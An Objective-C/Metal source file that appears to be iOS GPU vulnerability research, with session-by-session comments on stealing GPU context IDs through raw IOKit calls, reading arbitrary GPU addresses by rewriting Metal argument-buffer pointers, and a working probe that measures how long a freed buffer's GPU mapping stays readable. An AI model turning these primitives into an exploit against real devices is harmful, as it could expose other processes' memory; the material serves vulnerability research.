// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}


// GVA_REACH — Session 21 step 3. CORRECTION FIRST:
//
// xowner_arg reported foreignHits=184320, but the addresses prove those were
// NOT cross-owner: myGVA=0x1000001cd00 and the "external" GVAs ran
// 0x1000001d600..0x10000024900 — one contiguous arena, same process, same Metal
// device. Extra IOGPU connections in the SAME process do not create separate
// GPU address spaces. So that was ordinary intra-owner access. The probe's
// INTERPRET label was wrong and is corrected here. NOT a cross-owner primitive.
//
// What IS established: a clean (recDelta=0) arbitrary-GVA GPU read via the
// argument-buffer pointer slot. Now measure its REACH, which is the property
// that actually matters:
//   R1  arena-internal GVA           -> expect hit (control)
//   R2  arena-internal + large offset -> is there a bounds check?
//   R3  our own raw fixed GVA OUTSIDE the arena (0x2000000000, sel 8 exact)
//       with residency attempted several ways, since sel 11 mode 5 gave
//       0xe00002c2 on this build. Distinguish "unmapped/zero" from "denied".
//   R4  a GVA never allocated at all -> what does an invalid address do?
// Each result classified: hit / zero / other, plus cb status and recDelta.


// PURGE_WINDOW — Session 22. Stop chasing sel 11; use the PUBLIC carrier.
//
// WHY THE PREVIOUS DIRECTION WAS WRONG (external fine-grained evidence):
//  - rowanwang67 A15_FIXED_GVA_AND_H_PAGE_CENSUS states outright that GPU real
//    access under pool ctx ASID ("the first puzzle piece") is STILL NOT proven.
//    Their own sel 11 results are kr=0 with **o0=2**, i.e. not a clean success.
//    We were reverse-engineering an interface upstream itself never landed.
//  - Our local disasm did find the real signature (3 args, output pointer,
//    mode 1..6) but sel 11 stayed 0xe00002c2 even with a structureOutput, and
//    the table decl is {scalarIn=2, structIn=0, scalarOut=1}. Chasing the
//    selector/variant bit further is a rabbit hole.
//
// FIRST-PRINCIPLES REFRAME:
//   The property we need is "a GPU mapping that can be TORN DOWN and RESTORED".
//   It is NOT "a raw sel 8 fixed-GVA resource". A plain MTLBuffer already is
//   such a mapping, and Metal exposes the purgeable machinery PUBLICLY:
//       [buf setPurgeableState:MTLPurgeableStateEmpty]       -> evict
//       [buf setPurgeableState:MTLPurgeableStateNonVolatile] -> make resident
//   That is the userland carrier for IOGPUResource::setPurgeable. No ABI
//   guessing, no private entitlement, no raw resource.
//
// Combined with the Session 21 clean arbitrary-GVA read (argument-buffer
// pointer rewrite) we can finally CALIBRATE the mapping oracle against a
// KNOWN evict/restore cycle, then measure the deferred-unmap window.
//
//   A  calibrate: resident -> read must hit; Empty -> read must drop;
//      NonVolatile -> read must hit again. This proves the oracle detects
//      mapping state, which no prior probe could establish.
//   B  tear down: capture GVA, release the buffer, read the stale GVA over
//      time to see how long the mapping survives (deferred unmap window).
//   C  trigger: allocate/commit new work and see whether the stale read drops.
// Every phase gated by a control read; invalid rounds discarded.

static int rd(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
              id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}


// TEARDOWN_CAL — Session 22 step 2. Fix the calibration design, not the oracle.
//
// purge_window results and why they do NOT invalidate the oracle:
//   A: Shared-storage buffer, setPurgeableState(Empty) -> still 64/64 readable.
//      Shared storage is CPU-mapped by design; Empty need not tear the GPU
//      mapping. So emptyDropped=0 shows EVICTION NEVER HAPPENED, not that the
//      oracle is blind. Our calibration used a carrier that cannot evict.
//   B: victim=nil under ARC does not guarantee deallocation (the encoder /
//      argument encoder may still retain it). stale-readable 5/5 is therefore
//      an UNPROVEN negative, not evidence that teardown is invisible.
//
// Meanwhile gva_reach ALREADY proved the oracle returns 0 for addresses that
// are not mapped (arena+0x100000, arena+0x10000000, unallocated 0x3000000000),
// with zero faults. What is missing is a CONTROLLED teardown of an address
// that WAS mapped.
//
// This probe supplies exactly that, three independent ways:
//   T1 PRIVATE storage buffer (GPU-only residency) + Empty  -> should evict
//   T2 PRIVATE buffer explicitly released inside a scoped autoreleasepool,
//      with the GVA captured beforehand and no lingering retains
//   T3 allocate a large PRIVATE buffer to force real memory pressure, then
//      re-read the previously released GVA
// Each step re-verifies the control read; recoveryCount tracked throughout.

static int rd2(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
               id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}

static uint64_t gvaOf(id<MTLBuffer> b, MTLArgumentDescriptor* d, int off){
    id<MTLBuffer> sc=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(sc.contents,0x55,64);
    id<MTLArgumentEncoder> a=[gDev newArgumentEncoderWithArguments:@[d]];
    [a setArgumentBuffer:sc offset:0]; [a setBuffer:b offset:0 atIndex:0];
    return *(uint64_t*)((uint8_t*)sc.contents+off);
}


// VA_REUSE — Session 22 step 3. The decisive calibration.
//
// Evidence we already have:
//  - teardown_cal T1 private GVA = 0x10000058100 and T2 victim GVA = the SAME
//    0x10000058100 => LIFO VA reuse => T1's buffer WAS deallocated. So release
//    is real, and the mapping stayed GPU-readable >=500ms afterwards.
//  - gva_reach: never-mapped addresses read 0 with no fault => the oracle DOES
//    distinguish unmapped from mapped.
//  - IOGPUFamily strings include GARTReclaimInterval / iogpu_gart_interval_ms
//    and GARTReclaimTimeout => GART reclaim is PERIODIC, so the teardown window
//    may be seconds-scale, not the 500ms we sampled.
//
// Two questions this probe settles, each with a hard gate:
//  Q1 IS THE ORACLE BLIND? Free A, then allocate B. If B lands on A's VA
//     (LIFO), write a DIFFERENT canary and read that VA. Seeing B's canary
//     proves the oracle tracks reallocation => not blind.
//  Q2 HOW LONG DOES A FREED, NON-REUSED VA STAY MAPPED? Free a victim and do
//     NOT allocate anything afterwards; sample out to 10s while keeping the
//     GPU busy with commits on pre-existing buffers only.
// Everything gated by a control read; recoveryCount tracked.

static int rd3(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
               id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}
static uint64_t gvaOf2(id<MTLBuffer> b, MTLArgumentDescriptor* d, int off){
    id<MTLBuffer> sc=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(sc.contents,0x55,64);
    id<MTLArgumentEncoder> a=[gDev newArgumentEncoderWithArguments:@[d]];
    [a setArgumentBuffer:sc offset:0]; [a setBuffer:b offset:0 atIndex:0];
    return *(uint64_t*)((uint8_t*)sc.contents+off);
}
static void fillPriv(id<MTLBuffer> priv,id<MTLBuffer> stage,size_t bytes){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
    [be copyFromBuffer:stage sourceOffset:0 toBuffer:priv destinationOffset:0 size:bytes];
    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
}

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"va_reuse.log"] UTF8String],"w");
    logline("VA_REUSE begin — is the oracle blind, and how long does a freed VA persist?\n");
    if(setupMetal()!=0||setupArgPSO()!=0){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    const NSUInteger N=64; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t MINE=0xAAAA0000u, CA=0x11110000u, CB=0x22220000u, VC=0x33330000u;
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> ctrl=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> stage=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++) ((uint32_t*)ctrl.contents)[i]=MINE|i;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:ctrl offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0; for(int q=0;q<8;q++){ if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;} }
    uint64_t ctrlGVA=*(uint64_t*)(ap+off);
    int h,z,o,st;
    rd3(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    logline("GATE control hit=%d/%lu rec=%llu\n",h,(unsigned long)N,(unsigned long long)r0);
    if(h!=(int)N){logline("GATE FAIL\n");fclose(lf);_exit(2);}

    // ---- Q1: free A, allocate B, see whether B reuses A's VA ----
    uint64_t aGVA=0,bGVA=0;
    @autoreleasepool {
        id<MTLBuffer> A=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        aGVA=gvaOf2(A,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=CA|i;
        fillPriv(A,stage,BYTES);
        rd3(argBuf,ap,off,aGVA,dst,N,CA,&h,&z,&o,&st);
        logline("Q1 A GVA=%#llx resident hit=%d zero=%d other=%d\n",(unsigned long long)aGVA,h,z,o);
        A=nil;
    }
    @autoreleasepool {
        id<MTLBuffer> B=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        bGVA=gvaOf2(B,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=CB|i;
        fillPriv(B,stage,BYTES);
        logline("Q1 B GVA=%#llx  reuse=%s\n",(unsigned long long)bGVA,(bGVA==aGVA)?"YES (LIFO)":"no");
        int hA=0,zA=0,oA=0,hB=0,zB=0,oB=0;
        rd3(argBuf,ap,off,aGVA,dst,N,CA,&hA,&zA,&oA,&st);
        uint32_t firstA=((uint32_t*)dst.contents)[0];
        rd3(argBuf,ap,off,aGVA,dst,N,CB,&hB,&zB,&oB,&st);
        logline("Q1 read old VA: asCAN_A hit=%d | asCAN_B hit=%d zero=%d other=%d dst0=%08x\n",
                hA,hB,zB,oB,firstA);
        logline("Q1 VERDICT: %s\n",
                (bGVA==aGVA && hB==(int)N)?
                "ORACLE NOT BLIND — it tracks reallocation at the same VA":
                (bGVA!=aGVA?"B did not reuse A's VA; Q1 inconclusive on reuse":
                            "reuse happened but new canary not seen — investigate"));
        B=nil;
    }
    rd3(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    logline("Q1 post-control hit=%d\n",h);

    // ---- Q2: free a victim, allocate NOTHING, sample out to 10s ----
    uint64_t vGVA=0;
    @autoreleasepool {
        id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        vGVA=gvaOf2(V,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=VC|i;
        fillPriv(V,stage,BYTES);
        rd3(argBuf,ap,off,vGVA,dst,N,VC,&h,&z,&o,&st);
        logline("Q2 victim GVA=%#llx pre-free hit=%d zero=%d other=%d\n",
                (unsigned long long)vGVA,h,z,o,st);
        if(h!=(int)N){logline("Q2 GATE FAIL\n");fclose(lf);_exit(3);}
        V=nil;
    }
    const int ms[]={0,10,100,500,1000,2000,5000,10000};
    int prev=0, firstDrop=-1;
    for(int i=0;i<8;i++){
        int wait=ms[i]-prev; prev=ms[i];
        if(wait>0) usleep(wait*1000);
        // keep GPU busy using ONLY pre-existing buffers (no new allocations)
        metalCopy(ctrl,dst,N);
        rd3(argBuf,ap,off,vGVA,dst,N,VC,&h,&z,&o,&st);
        const char* tag=(h==(int)N)?"STILL MAPPED":(z==(int)N)?"ZERO(unmapped)":
                        (o>0)?"OTHER(reused?)":"partial";
        logline("Q2 +%dms hit=%d zero=%d other=%d st=%d %s\n",ms[i],h,z,o,st,tag);
        if(h!=(int)N && firstDrop<0){ firstDrop=ms[i];
            logline("Q2 FIRST DROP at +%dms\n",ms[i]); }
        rd3(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
        if(h!=(int)N){logline("Q2 control broken at +%dms — stop\n",ms[i]);break;}
    }
    logline("Q2 VERDICT: firstDrop=%dms -> %s\n",firstDrop,
            (firstDrop>=0)?"TEARDOWN WINDOW MEASURED on T8150":
            "freed VA stayed mapped through 10s (GART reclaim is periodic/long)");
    uint64_t rz=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rz,(long long)(rz-r0));
    logline("VA_REUSE done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
